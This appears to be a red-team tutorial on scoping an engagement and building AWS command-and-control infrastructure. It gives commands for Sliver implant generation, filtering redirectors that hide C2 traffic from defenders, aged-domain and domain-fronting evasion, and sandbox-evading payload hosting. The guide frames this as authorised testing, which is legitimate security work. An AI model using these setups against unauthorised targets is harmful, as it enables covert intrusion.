# Manual Red Team Infrastructure
A playbook for the administrative and technical logistics of a red team engagement. By Robert Cao.

## Learning Objectives
Hand you a playbook on how to complete the administrative and technical logistics for a red team engagement — from scoping and adversary emulation through standing up, wiring, and tearing down operational C2 infrastructure on AWS.

> **Authorization first.** Everything below assumes a signed scope, a written rules-of-engagement (ROE) document, and explicit permission. Red team infrastructure operated without authorization is just an attack. Don't build any of this until Step 0 is done.

## Step 0 — Define the Scope & Objectives
Kickoff calls and scoping meetings. Define:

- **Engagement Duration** — weeks/months.
- **Primary Goals** — testing enterprise security controls or SOC procedures.
- **Detection Risk** — blue team active or passive.
- **Get Out of Jail Free Card** — a designated resource vouching for your activities.
- **Lateral Limits** — off-limits areas.

Capture all of this in the ROE and get it signed before touching a keyboard.

## Step 1 — Leverage Threat Intel for Adversary Emulation
Threat intelligence = collecting, analyzing, applying info about adversaries. TTPs:

- **Tactics** — the *why* (Initial Access, Priv Esc).
- **Techniques** — the *how* (Spearphishing, Credential Dumping).
- **Procedures** — specific threat-group implementations.

Pick a real adversary whose behavior maps to the client's threat model, then emulate *their* TTPs rather than a generic kill chain.

## Step 2 — Develop a Tailored Attack Plan
Mapping intel to MITRE ATT&CK:

- Define the target industry.
- Download the latest Verizon DBIR.
- Find the industry section; map its top patterns to ATT&CK (Social Engineering = T1566, Basic Web App Attack = T1190).
- Identify actor motives (e.g. Financial).
- Google Dork: `site:attack.mitre.org "retail" "T1566" "T1190" "financially motivated"`.
- Open the matching MITRE Group (APT) page.

Creating the ATT&CK plan:

- Visit the group's MITRE page.
- ATT&CK Navigator > View.
- Google `"<APT> recent attacks"`.
- Outline the TTPs. Template — an Injects Plan with headers: `Tactic | Technique ID | Name | Description | Target | Command | Flag | MD5`.
- Develop the plan through each tactic in order.
- Use PowerPoint / Keynote / tldraw.com for a data-flow diagram of the attack chain.

## Step 3 — Design the C2 Infrastructure
Lay out the components before provisioning anything.

**Components:**
- **Cloud Hosting** — AWS/Azure/GCP free-tier, Terraform, Ansible, EC2s, VPCs.
- **Redirectors** — Nginx/Caddy/HAProxy, Cloudflare/CloudFront domain fronting, basic iptables redirector.
- **C2 Framework** — Sliver (free), Empire (free), Cobalt Strike (paid).
- **Additional** — bastion host, phishing server, payload server, logging server.

**3 core requirements:**
1. Goal + permission.
2. An attack plan emulating a threat actor.
3. Domain names to hide traffic.

### Acquiring Domains
Revive expired domains with legitimate history:

- Browse ExpiredDomains.net.
- Sort by BackLinks.
- Prioritize **WBY** (whois first seen) and **ABY** (archive.org first seen) — older, categorized domains blend in and are less likely to be blocked by web proxies.
- Check the domain's historical category (avoid anything previously flagged malicious).

### AWS Pricing & Costs (24/7 full operation)
| Host | Type | Monthly |
|---|---|---|
| Bastion | t3.micro | $0 (free tier) |
| Redirector | t3.micro | ~$7 |
| Phishing Server | t3.micro | ~$7 |
| Payload Server | t3.micro | ~$7 |
| Cobalt Strike Team Server | t3.small | ~$14 |
| RedELK Logging Server | t3.medium | ~$28 |

Grand total ~$65/mo (budget ~$120). Elastic IPv4 $0.005/hr; public IPv6 and private IPv4 free.

## Step 4 — Build the AWS Network
### Create the VPC
- Name `TestVPC`, IPv4 CIDR `10.0.0.0/16`, Amazon-provided IPv6, 1 AZ, 1 public + 1 private subnet, no NAT gateway.
- Enable DNS hostnames + DNS resolution.
- Add the IPv6 CIDR to the public subnet.

### Internet Gateway & Subnets
- Create `RedTeam-IGW`, attach to `TestVPC`.
- **Public subnet** — auto-assign IPv6, disable auto-assign public IPv4.
- **Private subnet** — auto-assign IPv4.
- **Public route table** — add `::/0` → IGW.
- **Private route table** — remove `::/0`, keep `10.0.0.0/16` (no default route out = no accidental egress from the C2 server).

## Step 5 — Create Security Groups
The instances launch into three security groups. Define them first — an instance with no SG, or an over-permissive one, is the fastest way to burn infra. Principle: each host only accepts what it strictly needs, from only the source that needs it.

Set `OPERATOR_IP` to your team's egress IP (or a small allowlist). Never use `0.0.0.0/0` for SSH.

### Bastion-SG (single entry point)
- **Inbound:** TCP 22 (SSH) from `OPERATOR_IP` only. If IPv6-only, allow your operator's IPv6 /128 or /64.
- **Outbound:** TCP 22 to `Public-SG` and `Private-SG` (to hop inward); TCP 443/80 to `0.0.0.0/0` for package updates.

### Public-SG (redirector / internet-facing)
- **Inbound:** TCP 80 and 443 from `0.0.0.0/0` **and** `::/0` (this is where victim/beacon traffic lands); TCP 22 from `Bastion-SG` only (management via bastion hop).
- **Outbound:** the C2 listener port (e.g. TCP 443 or 8443) to `Private-SG`; 80/443 to `0.0.0.0/0` for updates and Let's Encrypt.

### Private-SG (C2 server)
- **Inbound:** the C2 listener port from `Public-SG` (only the redirector may reach the C2); TCP 22 from `Bastion-SG` only.
- **Outbound:** restrict tightly — respond to established sessions; 80/443 to `0.0.0.0/0` only if the host needs to fetch packages during build (consider disabling after setup).

```bash
# Example: create the three SGs (adjust VPC id, ports, and OPERATOR_IP)
VPC=vpc-xxxxxxxx
aws ec2 create-security-group --group-name Bastion-SG --description "Bastion" --vpc-id $VPC
aws ec2 create-security-group --group-name Public-SG  --description "Redirector" --vpc-id $VPC
aws ec2 create-security-group --group-name Private-SG --description "C2" --vpc-id $VPC

# Bastion: SSH from operator only
aws ec2 authorize-security-group-ingress --group-name Bastion-SG \
  --protocol tcp --port 22 --cidr $OPERATOR_IP/32

# Redirector: 80/443 from the world, SSH from the bastion
aws ec2 authorize-security-group-ingress --group-name Public-SG --protocol tcp --port 80  --cidr 0.0.0.0/0
aws ec2 authorize-security-group-ingress --group-name Public-SG --protocol tcp --port 443 --cidr 0.0.0.0/0
aws ec2 authorize-security-group-ingress --group-name Public-SG --protocol tcp --port 22 --source-group Bastion-SG

# C2: listener only from the redirector, SSH only from the bastion
aws ec2 authorize-security-group-ingress --group-name Private-SG --protocol tcp --port 443 --source-group Public-SG
aws ec2 authorize-security-group-ingress --group-name Private-SG --protocol tcp --port 22  --source-group Bastion-SG
```

## Step 6 — Launch the EC2 Instances
### Bastion Host
Perimeter single entry point.
- Ubuntu, t3.micro, **public** subnet, IPv6-only (no public IPv4), `Bastion-SG`, 8GB gp3, termination protection on, IMDSv2 only.

```bash
chmod 600 bastion-key.pem
ssh -i bastion-key.pem ubuntu@[IPv6]
```

Cloudflare Tunnel (`cloudflared`) is optional for SSH in an IPv6-only environment where your operator network is IPv4-only.

### Redirector
Hides the C2's real IP and routes traffic.
- Ubuntu, t2.micro, **public** subnet, IPv6-only, `Public-SG`, 8GB gp3.
- Reach it via the bastion hop.

### C2 Server
- Ubuntu, t2.micro, **private** subnet, no public IP, `Private-SG`, 20GB gp3 encrypted.
- Reachable only from within the bastion (and, on its listener port, from the redirector).

Use SSH `ProxyJump` through the bastion for all inward management:

```
# ~/.ssh/config
Host bastion
    HostName [BASTION_IPv6]
    User ubuntu
    IdentityFile ~/.ssh/bastion-key.pem

Host c2
    HostName 10.0.<private-ip>
    User ubuntu
    IdentityFile ~/.ssh/c2-key.pem
    ProxyJump bastion
```

```bash
ssh c2   # transparently hops bastion -> C2
```

## Step 7 — Configure the Redirector
The redirector never runs the C2 — it only relays beacon traffic to the C2 server so the real team server IP never touches the internet. Two approaches, pick per operation.

### A. Dumb pipe (socat / iptables)
Blindly forwards a port to the C2. Simple, but forwards everything — pair it with a strict SG and use only when a filtering layer isn't required.

```bash
# socat: forward TCP 443 to the C2's listener over the private network
sudo socat TCP6-LISTEN:443,fork,reuseaddr TCP:[10.0.<c2-private-ip>]:443

# iptables alternative (enable forwarding, then DNAT/SNAT)
sudo sysctl -w net.ipv4.ip_forward=1
sudo iptables -t nat -A PREROUTING -p tcp --dport 443 -j DNAT --to-destination 10.0.<c2-ip>:443
sudo iptables -t nat -A POSTROUTING -j MASQUERADE
```

### B. Filtering redirector (nginx / Apache mod_rewrite)
Preferred for real ops. Inspects requests and forwards **only** legitimate C2 traffic — matching your malleable profile's URIs, User-Agent, and headers — while everything else (scanners, blue-team probes, curious analysts) gets served a decoy site or a redirect to a benign domain.

**nginx reverse proxy** — proxy only known-good paths, drop the rest:

```nginx
server {
    listen 443 ssl;
    server_name your-aged-domain.com;
    ssl_certificate     /etc/letsencrypt/live/your-aged-domain.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/your-aged-domain.com/privkey.pem;

    # Legit C2 traffic: correct URI + expected User-Agent -> forward to team server
    location /api/v1/ {
        if ($http_user_agent !~* "ExpectedBeaconUA") { return 302 https://www.example-benign.com; }
        proxy_pass https://10.0.<c2-ip>:443;
        proxy_ssl_verify off;
    }

    # Everything else: send it somewhere boring
    location / { return 302 https://www.example-benign.com; }
}
```

**Apache mod_rewrite** — same idea, gate on UA/URI then proxy:

```apache
RewriteEngine On
# Only forward beacon traffic that matches profile; else redirect away
RewriteCond %{HTTP_USER_AGENT}  ExpectedBeaconUA        [NC]
RewriteCond %{REQUEST_URI}      ^/api/v1/               [NC]
RewriteRule ^.*$  https://10.0.<c2-ip>:443%{REQUEST_URI}  [P,L]
RewriteRule ^.*$  https://www.example-benign.com/  [R=302,L]
```

Keep the redirect target a real, unrelated site — categorized and harmless. The goal: an analyst who pokes the redirector sees a legitimate web page, not a C2.

## Step 8 — Install & Start the C2 Framework
Install the C2 on the **private** server. It should never be internet-reachable — the redirector is its only inbound path, and you drive it over the bastion.

### Sliver (free default)
```bash
# On the C2 server (via ssh c2)
curl https://sliver.sh/install | sudo bash
# starts the sliver-server systemd unit

# Generate an operator config for remote (multiplayer) use
sudo sliver-server operator --name robert --lhost 127.0.0.1 --save ./robert.cfg
```

Start a listener that matches your redirector/profile, then generate an implant:

```
# Inside the sliver console (sudo sliver-server -> console, or `sliver` client)
https --lhost 0.0.0.0 --lport 443          # HTTPS listener the redirector forwards to
generate beacon --http your-aged-domain.com --save /opt/payloads/
```

### Cobalt Strike (paid alternative)
```bash
# On the C2 (team) server
./teamserver <C2_PRIVATE_IP> <StrongPassword> </path/to/malleable.profile>
```
Connect with the Cobalt Strike GUI client through the bastion tunnel (below). Match the malleable C2 profile to the redirector rules from Step 7.

### Connecting through the bastion (SSH port-forward)
Never expose the C2 management/multiplayer port. Tunnel it over SSH via the bastion, then point your local client at `localhost`:

```bash
# Forward local 31337 -> C2's Sliver multiplayer port, hopping the bastion
ssh -N -L 31337:localhost:31337 c2

# Then locally:
sliver-client import robert.cfg
sliver-client            # connects to 127.0.0.1:31337 over the tunnel
```

The same `-L` pattern works for the Cobalt Strike team server port (default 50050).

## Step 9 — Wire Up Domains, DNS & TLS
The aged domain from Step 3 has to actually resolve to the redirector and serve valid HTTPS, or your beacons won't check in.

### Point DNS at the redirector
At your registrar/DNS provider, create records for the **redirector's** public address:
- `A` → redirector IPv4 (if it has one), and/or `AAAA` → redirector IPv6.
- Optionally a `CNAME` for a subdomain used by beacons.

Never point DNS at the C2 server — only the redirector.

### Provision a TLS cert (Let's Encrypt / certbot)
HTTPS beacons need a valid cert on the redirector:

```bash
# On the redirector
sudo apt update && sudo apt install -y certbot python3-certbot-nginx
sudo certbot --nginx -d your-aged-domain.com     # obtains + installs, auto-configures nginx
# or standalone if not fronting with nginx yet:
sudo certbot certonly --standalone -d your-aged-domain.com
```
Certbot installs a renewal timer automatically — confirm with `systemctl list-timers | grep certbot`.

### Domain fronting (optional)
Front C2 traffic through a high-reputation CDN so the observed SNI/host is a trusted provider, not your domain:
- **Cloudflare / Amazon CloudFront** — put the CDN in front of the redirector; beacons connect to the CDN edge and the `Host` header routes to your distribution.
- Note that most major CDNs have curtailed classic domain fronting — validate it still works on your chosen provider before relying on it, and treat CDN category reputation (not just the domain) as part of your evasion posture.

## Step 10 — Stand Up Support Servers
Keep these on separate hosts from the C2 so burning one doesn't burn the team server. Provision each like the redirector (public subnet, `Public-SG`, reached via bastion).

### Phishing Server
Delivers the initial-access lure (email/landing page).
- Ubuntu, t3.micro, public subnet, its own aged domain + TLS (Step 9).
- Deploy GoPhish or a custom mail/landing stack; harden SPF/DKIM/DMARC on the sending domain so mail actually lands.
- Keep it isolated from the C2 — a takedown of the phishing domain must not touch C2.

### Payload Server
Hosts stagers/artifacts the phish points to.
- Ubuntu, t3.micro, public subnet, TLS.
- Serve payloads over HTTPS from a categorized domain; gate downloads (one-time URLs, UA/geo/IP allowlisting) so only the target — not sandboxes or blue team — can pull the artifact.
- Log every request for later reporting.

### RedELK Logging Server
**What it is:** a red-team SIEM (Elasticsearch + Logstash + Kibana) that centralizes logs from your redirectors and C2 and gives you real-time operational awareness.
**Why log:** you need a full record of every action for deconfliction, blue-team detection insight, and the final report — and to spot when your infra is being investigated.
- Ubuntu, t3.medium (needs the RAM), private/back-end placement, reached via bastion.
- Ship redirector access logs and C2 logs into RedELK; use its alarms to flag when a blue team probes or IOC-scans your redirectors.
- Deploy per the project's install docs (see References) — it ships filebeat shippers you install on each redirector/C2 host.

## Step 11 — Operational Security & Teardown
- **Log everything, continuously.** RedELK plus per-host logs. If it's not logged, it didn't happen (for the report) — and you can't deconflict with the blue team.
- **Rotate burned redirectors.** If a redirector or domain gets blocked/flagged, retire it and cut over beacons to a fresh redirector/domain. Never reuse a burned domain.
- **Compartmentalize.** Redirectors and phishing/payload hosts are disposable; the C2 server is not — keep it off the internet and behind the bastion at all times.
- **Preserve evidence, then tear down cleanly.** After the engagement: export all logs and artifacts for the report, then destroy the infrastructure (terminate instances, release Elastic IPs, delete security groups and the VPC). Terraform `destroy` if you built with IaC.
- **Return the domains and decommission credentials.** Revoke certs, rotate/expire operator configs and team-server passwords, and let sacrificial domains lapse.
- Keep the ROE and the "get out of jail free" contact reachable through the *entire* lifecycle, including teardown.

## References
- MITRE ATT&CK — https://attack.mitre.org
- Verizon Data Breach Investigations Report (DBIR) — https://www.verizon.com/business/resources/reports/dbir/
- ExpiredDomains.net — https://www.expireddomains.net
- Sliver C2 — https://github.com/BishopFox/sliver
- RedELK — https://github.com/outflanknl/RedELK
- certbot / Let's Encrypt — https://certbot.eff.org
